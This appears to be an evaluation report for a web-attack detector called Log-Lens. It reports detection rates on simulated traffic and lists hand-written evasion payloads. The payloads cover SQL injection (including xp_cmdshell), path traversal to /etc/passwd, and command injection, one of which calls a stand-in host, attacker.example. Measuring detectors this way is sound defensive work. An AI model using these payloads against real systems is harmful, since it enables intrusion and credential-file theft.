# Log-Lens evaluation

10 simulated days (days 40 to 49, seed 7). Each row counts attacking addresses, so one alert is one address caught for one technique.

| Technique | Caught | False alarms | Missed | Precision | Recall |
|---|---|---|---|---|---|
| T1078 | 10 | 0 | 0 | 1.00 | 1.00 |
| T1110.001 | 20 | 0 | 10 | 1.00 | 0.67 |
| T1110.003 | 10 | 0 | 0 | 1.00 | 1.00 |
| T1190 | 40 | 0 | 0 | 1.00 | 1.00 |
| T1595.002 | 20 | 0 | 0 | 1.00 | 1.00 |

## Single requests with attack payloads

66,790 web requests, of which 1,405 carried a payload.

- Payload requests flagged: 1,405 of 1,405 (100.0%)
- Ordinary requests wrongly flagged: 0 of 65,385

## Hand-written hard cases

The simulator's payloads come from the same families the rules look for, so the numbers above are an upper bound. These requests were written after the rules and the rules were not changed to fit them.

Evasions caught: **6 of 16**

| Family | Payload | Caught |
|---|---|---|
| SQL injection | `1/**/UNION/**/SELECT/**/password/**/FROM/**/users` | no |
| SQL injection | `1 uNiOn\nSeLeCt null,null` | yes |
| SQL injection | `x' \|\| '1'='1` | no |
| SQL injection | `x' OR 'x' LIKE 'x` | no |
| SQL injection | `admin' /*` | no |
| SQL injection | `1 AND 1=1` | no |
| SQL injection | `1;EXEC xp_cmdshell('dir')` | no |
| SQL injection | `1' AND extractvalue(1,concat(0x7e,version()))-- -` | no |
| path traversal | `..%252f..%252f..%252fetc%252fpasswd` | yes |
| path traversal | `..;/..;/..;/etc/passwd` | yes |
| path traversal | `%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd` | yes |
| path traversal | `/var/www/../../etc/passwd` | yes |
| path traversal | `....\\....\\windows\\system32\\drivers\\etc\\hosts` | no |
| command injection | `8.8.8.8;${IFS}cat${IFS}/etc/passwd` | yes |
| command injection | `8.8.8.8%0aid` | no |
| command injection | `8.8.8.8\|nslookup attacker.example` | no |

Harmless searches wrongly flagged: **4 of 10**

| Search | Flagged as |
|---|---|
| `don't stop me now` | not flagged |
| `union select tutorial` | SQL injection |
| `what does ../ mean in a path` | not flagged |
| `cat; dog; rabbit names` | not flagged |
| `sleep(8 hours) tracker` | SQL injection |
| `Tom & Jerry && friends` | not flagged |
| `/etc/passwd file format explained` | path traversal |
| `1' 2" pipe size` | not flagged |
| `it's 100% legit` | not flagged |
| `information_schema vs pg_catalog` | SQL injection |
